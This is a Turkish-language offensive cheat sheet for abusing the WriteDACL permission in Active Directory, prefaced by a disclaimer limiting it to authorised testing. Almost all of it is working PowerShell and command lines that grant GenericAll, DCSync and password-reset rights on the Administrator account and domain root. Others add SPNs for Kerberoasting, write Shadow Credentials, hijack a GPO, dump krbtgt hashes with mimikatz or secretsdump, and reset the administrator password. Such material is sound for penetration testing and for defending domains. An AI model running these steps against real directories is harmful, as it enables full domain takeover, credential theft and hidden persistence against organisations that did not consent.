# WriteDACL Cheatsheet — Active Directory

> **Uyarı:** Bu belge yalnızca güvenlik testleri, Red Team operasyonları ve laboratuvar ortamları içindir.  
> İzinsiz kullanım yasa dışıdır.

---

## WriteDACL Nedir?

`WriteDACL` (`Write-Discretionary Access Control List`) — bir AD nesnesinin **izin listesini (DACL) değiştirme** yetkisidir.  
Bu yetkiye sahip olan kullanıcı, hedef nesneye **istediği başka herhangi bir yetkiyi ekleyebilir** — buna `GenericAll`, `WriteOwner` ve `DCSync` yetkileri de dahildir.

---

## Tüm Kullanıcılar
```powershell
Get-DomainObjectAcl | Where-Object {$_.ActiveDirectoryRights -eq "WriteDACL"} | Select-Object @{Name="PrincipalName"; Expression={Convert-SidToName $_.SecurityIdentifier}},@{Name="ObjectSid"; Expression={Convert-SidToName $_.ObjectSid}},ActiveDirectoryRights -Unique
```

## Belirli Bir Kullanıcı
```powershell
Get-DomainObjectAcl -Identity jkimmich | Where-Object {$_.ActiveDirectoryRights -eq "WriteDACL"} | Select-Object @{Name="PrincipalName"; Expression={Convert-SidToName $_.SecurityIdentifier}},ActiveDirectoryRights -Unique
```
---

## Yetkiler Hiyerarşisi

```
WriteDACL
  └─► GenericAll ekle        → tam kontrol
  └─► WriteOwner ekle        → sahipliği al
  └─► DCSync yetkileri ekle  → domain hash dump
  └─► Kerberoasting için SPN yaz
  └─► Shadow Credentials yaz
  └─► ACE kalıcı hale getir (backdoor)
```

---

## 1. Hedef Nesneye GenericAll Yetkisi Verme

```powershell
# jkimmich → administrator üzerinde GenericAll
$sid = (Get-ADUser "jkimmich").SID
$identity = New-Object System.Security.Principal.SecurityIdentifier($sid)
$ntAccount = $identity.Translate([System.Security.Principal.NTAccount])

$target = [ADSI]"LDAP://CN=Administrator,CN=Users,DC=lab,DC=local"
$acl = $target.psbase.ObjectSecurity

$ace = New-Object System.DirectoryServices.ActiveDirectoryAccessRule(
    $ntAccount,
    [System.DirectoryServices.ActiveDirectoryRights]::GenericAll,
    [System.Security.AccessControl.AccessControlType]::Allow,
    [System.DirectoryServices.ActiveDirectorySecurityInheritance]::None
)
$acl.AddAccessRule($ace)
$target.psbase.CommitChanges()
```

---

## 2. DCSync Yetkisi Verme (Domain Ele Geçirme)

DCSync için 3 genişletilmiş yetki (ExtendedRight) gereklidir:

| GUID | Yetki |
|------|-------|
| `1131f6aa-9c07-11d1-f79f-00c04fc2dcd2` | DS-Replication-Get-Changes |
| `1131f6ad-9c07-11d1-f79f-00c04fc2dcd2` | DS-Replication-Get-Changes-All |
| `89e95b76-444d-4c62-991a-0facbeda640c` | DS-Replication-Get-Changes-In-Filtered-Set |

```powershell
$domain = [ADSI]"LDAP://DC=lab,DC=local"
$sid    = (Get-ADUser "jkimmich").SID
$ntAcct = (New-Object System.Security.Principal.SecurityIdentifier($sid)).Translate(
              [System.Security.Principal.NTAccount])
$acl    = $domain.psbase.ObjectSecurity

$guids = @(
    "1131f6aa-9c07-11d1-f79f-00c04fc2dcd2",
    "1131f6ad-9c07-11d1-f79f-00c04fc2dcd2",
    "89e95b76-444d-4c62-991a-0facbeda640c"
)

foreach ($g in $guids) {
    $ace = New-Object System.DirectoryServices.ActiveDirectoryAccessRule(
        $ntAcct,
        [System.DirectoryServices.ActiveDirectoryRights]::ExtendedRight,
        [System.Security.AccessControl.AccessControlType]::Allow,
        [Guid]$g,
        [System.DirectoryServices.ActiveDirectorySecurityInheritance]::None,
        [Guid]::Empty
    )
    $acl.AddAccessRule($ace)
}
$domain.psbase.CommitChanges()

# Sonrasında Mimikatz / Impacket ile:
# mimikatz # lsadump::dcsync /domain:lab.local /user:krbtgt
# secretsdump.py lab/jkimmich@dc01 -just-dc
```

---

## 3. Parola Sıfırlama (ForceChangePassword)

```powershell
$target  = [ADSI]"LDAP://CN=Administrator,CN=Users,DC=lab,DC=local"
$sid     = (Get-ADUser "jkimmich").SID
$ntAcct  = (New-Object System.Security.Principal.SecurityIdentifier($sid)).Translate(
               [System.Security.Principal.NTAccount])
$acl     = $target.psbase.ObjectSecurity

$resetGuid = [Guid]"00299570-246d-11d0-a768-00aa006e0529"

$ace = New-Object System.DirectoryServices.ActiveDirectoryAccessRule(
    $ntAcct,
    [System.DirectoryServices.ActiveDirectoryRights]::ExtendedRight,
    [System.Security.AccessControl.AccessControlType]::Allow,
    $resetGuid,
    [System.DirectoryServices.ActiveDirectorySecurityInheritance]::None,
    [Guid]::Empty
)
$acl.AddAccessRule($ace)
$target.psbase.CommitChanges()

# Yetki verildikten sonra parolayı sıfırla:
net user administrator Passw0rd123! /domain
# veya:
Set-ADAccountPassword -Identity administrator -Reset -NewPassword (ConvertTo-SecureString "Passw0rd123!" -AsPlainText -Force)
```

---

## 4. Kerberoasting İçin SPN Yazma

```powershell
# WriteSPN yetkisini ver
$target = [ADSI]"LDAP://CN=TargetUser,CN=Users,DC=lab,DC=local"
$sid    = (Get-ADUser "jkimmich").SID
$ntAcct = (New-Object System.Security.Principal.SecurityIdentifier($sid)).Translate(
              [System.Security.Principal.NTAccount])
$acl    = $target.psbase.ObjectSecurity

$ace = New-Object System.DirectoryServices.ActiveDirectoryAccessRule(
    $ntAcct,
    [System.DirectoryServices.ActiveDirectoryRights]::WriteProperty,
    [System.Security.AccessControl.AccessControlType]::Allow,
    [Guid]"f3a64788-5306-11d1-a9c5-0000f80367c1",  # servicePrincipalName öznitelik GUID'i
    [System.DirectoryServices.ActiveDirectorySecurityInheritance]::None,
    [Guid]::Empty
)
$acl.AddAccessRule($ace)
$target.psbase.CommitChanges()

# SPN ekle, ardından Kerberoasting uygula:
Set-ADUser TargetUser -ServicePrincipalNames @{Add="HTTP/fake.lab.local"}
# Rubeus.exe kerberoast /outfile:hashes.txt
```

---

## 5. Shadow Credentials (PKINIT Saldırısı)

```powershell
# msDS-KeyCredentialLink yazma yetkisi ver
$keyCredGuid = [Guid]"5b47d60f-6090-40b2-9f37-2a4de88f3063"

$ace = New-Object System.DirectoryServices.ActiveDirectoryAccessRule(
    $ntAcct,
    [System.DirectoryServices.ActiveDirectoryRights]::WriteProperty,
    [System.Security.AccessControl.AccessControlType]::Allow,
    $keyCredGuid,
    [System.DirectoryServices.ActiveDirectorySecurityInheritance]::None,
    [Guid]::Empty
)
$acl.AddAccessRule($ace)
$target.psbase.CommitChanges()

# Whisker / pywhisker ile istismar:
# Whisker.exe add /target:administrator
# pywhisker.py -d lab.local -u jkimmich -p 'Pass' --target administrator --action add
```

---

## 6. OU Üzerinde GenericAll Verme (Tüm Alt Nesneler)

```powershell
$ou     = [ADSI]"LDAP://OU=Finance,DC=lab,DC=local"
$sid    = (Get-ADUser "jkimmich").SID
$ntAcct = (New-Object System.Security.Principal.SecurityIdentifier($sid)).Translate(
              [System.Security.Principal.NTAccount])
$acl    = $ou.psbase.ObjectSecurity

$ace = New-Object System.DirectoryServices.ActiveDirectoryAccessRule(
    $ntAcct,
    [System.DirectoryServices.ActiveDirectoryRights]::GenericAll,
    [System.Security.AccessControl.AccessControlType]::Allow,
    [System.DirectoryServices.ActiveDirectorySecurityInheritance]::Descendents,
    [Guid]::Empty
)
$acl.AddAccessRule($ace)
$ou.psbase.CommitChanges()
```

---

## 7. GPO Üzerinde WriteDACL → GPO Hijack

```powershell
# GPO GUID değerini bul
Get-GPO -All | Select DisplayName, Id

# GPO'nun AD nesnesine WriteDACL/GenericAll ver
$gpoGuid = "{XXXXXXXX-XXXX-XXXX-XXXX-XXXXXXXXXXXX}"
$gpo = [ADSI]"LDAP://CN=$gpoGuid,CN=Policies,CN=System,DC=lab,DC=local"

$ace = New-Object System.DirectoryServices.ActiveDirectoryAccessRule(
    $ntAcct,
    [System.DirectoryServices.ActiveDirectoryRights]::GenericAll,
    [System.Security.AccessControl.AccessControlType]::Allow,
    [System.DirectoryServices.ActiveDirectorySecurityInheritance]::None
)
$gpo.psbase.ObjectSecurity.AddAccessRule($ace)
$gpo.psbase.CommitChanges()

# GPO içeriğini değiştir (SYSVOL yazma yetkisi gereklidir):
# SharpGPOAbuse.exe --AddComputerTask --TaskName "pwn" --Command "cmd.exe" --Arguments "/c ..."
```

---

## 8. Mevcut ACE'leri Kontrol Etme

```powershell
# Hedef nesnenin DACL kayıtlarını göster
$obj = [ADSI]"LDAP://CN=Administrator,CN=Users,DC=lab,DC=local"
$acl = $obj.psbase.ObjectSecurity
$acl.GetAccessRules($true, $true, [System.Security.Principal.NTAccount]) |
    Select IdentityReference, ActiveDirectoryRights, AccessControlType |
    Format-Table -AutoSize

# BloodHound ile grafik analiz:
# SharpHound.exe -c All
# Cypher: MATCH p=shortestPath((u:User)-[r:WriteDacl*1..]->(n)) RETURN p
```

---

## 9. Eklenen ACE'yi Silme (Temizlik / Cleanup)

```powershell
$target = [ADSI]"LDAP://CN=Administrator,CN=Users,DC=lab,DC=local"
$acl    = $target.psbase.ObjectSecurity

$sid    = (Get-ADUser "jkimmich").SID
$ntAcct = (New-Object System.Security.Principal.SecurityIdentifier($sid)).Translate(
              [System.Security.Principal.NTAccount])

$rules = $acl.GetAccessRules($true, $false, [System.Security.Principal.NTAccount]) |
    Where-Object { $_.IdentityReference -eq $ntAcct }

foreach ($rule in $rules) {
    $acl.RemoveAccessRule($rule)
}
$target.psbase.CommitChanges()
Write-Host "ACE silindi."
```

---

## Saldırı Vektörü Özeti

| Saldırı | Gereken Yetki | Sonuç |
|-------|-------------|--------|
| GenericAll ver | WriteDACL | Tam kontrol |
| DCSync yetkileri ekle | WriteDACL @ domain root | krbtgt hash dump |
| Parola sıfırla | WriteDACL + ExtendedRight | Hesabı ele geçirme |
| Kerberoasting | WriteDACL + WriteProperty | Çevrimdışı hash kırma |
| Shadow Credentials | WriteDACL + WriteProperty | Sertifika ile kimlik doğrulama |
| GPO Hijack | WriteDACL @ GPO | Lateral movement / kalıcılık |
| OU GenericAll | WriteDACL @ OU | Tüm alt nesneler |

---

## Faydalı Araçlar

| Araç | Kullanım |
|------|----------|
| `BloodHound` | WriteDACL yollarını grafik olarak gösterme |
| `SharpHound` | AD bilgi toplama |
| `PowerView` | `Add-DomainObjectAcl`, `Get-DomainObjectAcl` |
| `mimikatz` | DCSync sonrası hash dump |
| `impacket/secretsdump` | Uzaktan DCSync |
| `Whisker / pywhisker` | Shadow Credentials |
| `Rubeus` | Kerberoasting, bilet işlemleri |
| `SharpGPOAbuse` | GPO üzerinden kod çalıştırma |

---

## PowerView ile Kısa Sözdizimi

```powershell
# WriteDACL yetkisi ekle (PowerView)
Add-DomainObjectAcl -TargetIdentity administrator `
                    -PrincipalIdentity jkimmich `
                    -Rights WriteDacl

# GenericAll ekle
Add-DomainObjectAcl -TargetIdentity administrator `
                    -PrincipalIdentity jkimmich `
                    -Rights All

# DCSync yetkileri ekle
Add-DomainObjectAcl -TargetIdentity "DC=lab,DC=local" `
                    -PrincipalIdentity jkimmich `
                    -Rights DCSync

# Mevcut ACL kayıtlarını kontrol et
Get-DomainObjectAcl -Identity administrator -ResolveGUIDs |
    Where-Object { $_.SecurityIdentifier -match (Get-ADUser jkimmich).SID }
```

---

*Hazırlanan: AD Güvenlik Cheat Sheet — WriteDACL Saldırı Yolları*
